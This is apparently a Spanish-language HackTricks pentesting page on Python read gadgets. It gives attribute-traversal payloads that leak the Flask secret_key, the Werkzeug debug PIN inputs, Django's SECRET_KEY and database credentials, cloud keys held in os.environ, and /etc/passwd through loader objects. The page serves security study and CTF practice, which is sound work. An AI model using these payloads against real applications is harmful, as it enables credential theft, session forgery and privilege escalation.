# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Gadgets internos de lectura de Python

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Información básica

Diferentes vulnerabilidades, como [**cadenas de formato de Python**](bypass-python-sandboxes/index.html#python-format-string) o la [**contaminación de clases**](class-pollution-pythons-prototype-pollution.md), podrían permitirte **leer datos internos de Python, pero no ejecutar código**. Por lo tanto, un pentester tendrá que aprovechar al máximo estos permisos de lectura para **obtener privilegios sensibles y escalar la vulnerabilidad**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask: leer la clave secreta

La página principal de una aplicación Flask probablemente tendrá el objeto global **`app`** , donde está **configurado el secreto**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

En este caso, es posible acceder a este objeto usando cualquier gadget para **acceder a objetos globales** de la [**página sobre cómo eludir los entornos aislados de Python**](bypass-python-sandboxes/index.html).

Si **la vulnerabilidad está en un archivo Python diferente**, necesitas un gadget para recorrer los archivos y llegar al principal, a fin de **acceder al objeto global `app.secret_key`** y poder [**escalar privilegios** conociendo esta clave](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Una carga útil como esta [de este artículo](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Usa esta carga útil para **leer `app.secret_key`**. Si el error original también te permite escribir (por ejemplo, mediante contaminación de clases), se puede usar la misma ruta para sustituirla y firmar cookies de Flask con más privilegios.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug: machine_id y UUID del nodo

[**Con estas cargas útiles de este artículo**](https://vozec.fr/writeups/tweedle-dum-dee/), podrás acceder a **machine_id** y al **UUID** del nodo, que son los **datos privados** que necesitas para [**generar el PIN de Werkzeug**](../../network-services-pentesting/pentesting-web/werkzeug.md) y acceder a la consola de Python en `/console` si el **modo de depuración está habilitado**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Ten en cuenta que puedes obtener la **ruta local del servidor a `app.py`** provocando algún **error** en la página web que te **muestre la ruta**.

Si la vulnerabilidad está en otro archivo Python, consulta el truco anterior de Flask para acceder a los objetos del archivo Python principal.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django: SECRET_KEY y módulo de configuración

El objeto de configuración de Django se almacena en caché en `sys.modules` cuando se inicia la aplicación. Con solo primitivas de lectura, puedes revelar **`SECRET_KEY`**, las claves alternativas, las credenciales de la base de datos o las sales de firma:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Si el gadget vulnerable está en otro módulo, recorre primero los globales:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` es tan valioso como el `SECRET_KEY` actual: sigue validando valores firmados antiguos durante la rotación.<sup>[[1]](#references)</sup> Revela también `SESSION_ENGINE` y `SESSION_SERIALIZER` para determinar rápidamente si el impacto se limita a la falsificación de cookies o si es algo más grave. Para más detalles sobre el impacto web, consulta la [**página de pruebas de penetración de Django**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Gadgets del cargador de módulos: leer código fuente y archivos

Los módulos de Python cargados suelen conservar un `__loader__`. Los cargadores basados en archivos suelen exponer `get_source()` y `get_data()`, que son **primitivas de solo lectura** perfectas cuando ya puedes acceder a un objeto de módulo, pero no a `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Esto resulta muy útil para volcar **módulos de configuración, planos, archivos auxiliares o rutas ocultas** y recuperar claves de API, DSN, rutas de indicadores o puntos de entrada adicionales para gadgets.

Si solo tienes enumeración de subclases, busca el cargador por nombre en lugar de codificar un índice:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Variables globales de los marcos de generadores y corrutinas

Si puedes crear o acceder a un objeto generador o corrutina, su marco puede filtrar variables globales **sin necesidad de ningún gadget de función `__globals__`**. Esto resulta útil contra filtros que solo bloquean nombres dunder y pasan por alto atributos del marco como `gi_frame`, `ag_frame`, `cr_frame` o `f_globals`:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Una vez que tengas las variables globales del marco, continúa exactamente igual que con los otros gadgets (`sys.modules`, objetos de configuración, `os.environ`, etc.). Los escapes de sandbox recientes vuelven a descubrir esta técnica porque `gi_frame` y `f_globals` no son atributos dunder y suelen superar las listas de denegación ingenuas.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Variables de entorno y credenciales de la nube mediante módulos cargados

Muchos entornos aislados todavía importan `os` o `sys` en algún punto. Puedes aprovechar cualquier función accesible mediante `__init__.__globals__` para llegar al módulo `os` ya importado y volcar **variables de entorno** que contengan tokens de API, claves de la nube o indicadores:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Si se filtra el índice de subclase, usa cargadores:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

A menudo, las variables de entorno son los únicos secretos necesarios para pasar de la lectura al compromiso total (claves de IAM en la nube, URL de bases de datos, claves de firma, etc.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Contaminación de clases en Django-Unicorn (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), versiones afectadas `<0.61.0`) permitía la **contaminación de clases** mediante solicitudes de componentes diseñadas con ese fin. Una ruta de propiedad como `__init__.__globals__` podía acceder a las variables globales del módulo del componente y a los módulos importados; el aviso demuestra cómo sobrescribir `SECRET_KEY` de Django y valores en `os.environ`, en lugar de realizar un exploit de solo lectura.<sup>[[5]](#references)</sup> Si un fallo distinto permite leer el mismo grafo de objetos, esas variables globales pueden revelar configuración y credenciales sin necesidad de ejecutar código.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Colecciones de gadgets para encadenarlos

Los CTF recientes y la investigación sobre pyjails muestran cadenas de lectura fiables construidas únicamente con acceso a atributos y enumeración de subclases. Listas mantenidas por la comunidad, como [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), catalogan cientos de gadgets mínimos que puedes combinar para recorrer desde los objetos hasta `__globals__`, `sys.modules` y, finalmente, llegar a datos sensibles.<sup>[[2]](#references)</sup> Prefiere las **búsquedas basadas en atributos o nombres** a los índices de subclases sin procesar, porque la posición de `os._wrap_close`, `FileLoader` y `warnings.catch_warnings`, etc., cambia entre versiones de Python y según las bibliotecas adicionales importadas.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Documentación de Django sobre firmas criptográficas](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker: wiki de gadgets para sandboxes de Python](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / administrador de tareas / writeup](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum y Dee: writeup de FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Vulnerabilidad de contaminación de clases en Django-Unicorn, que puede provocar RCE, XSS, DoS y elusión de autenticación (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
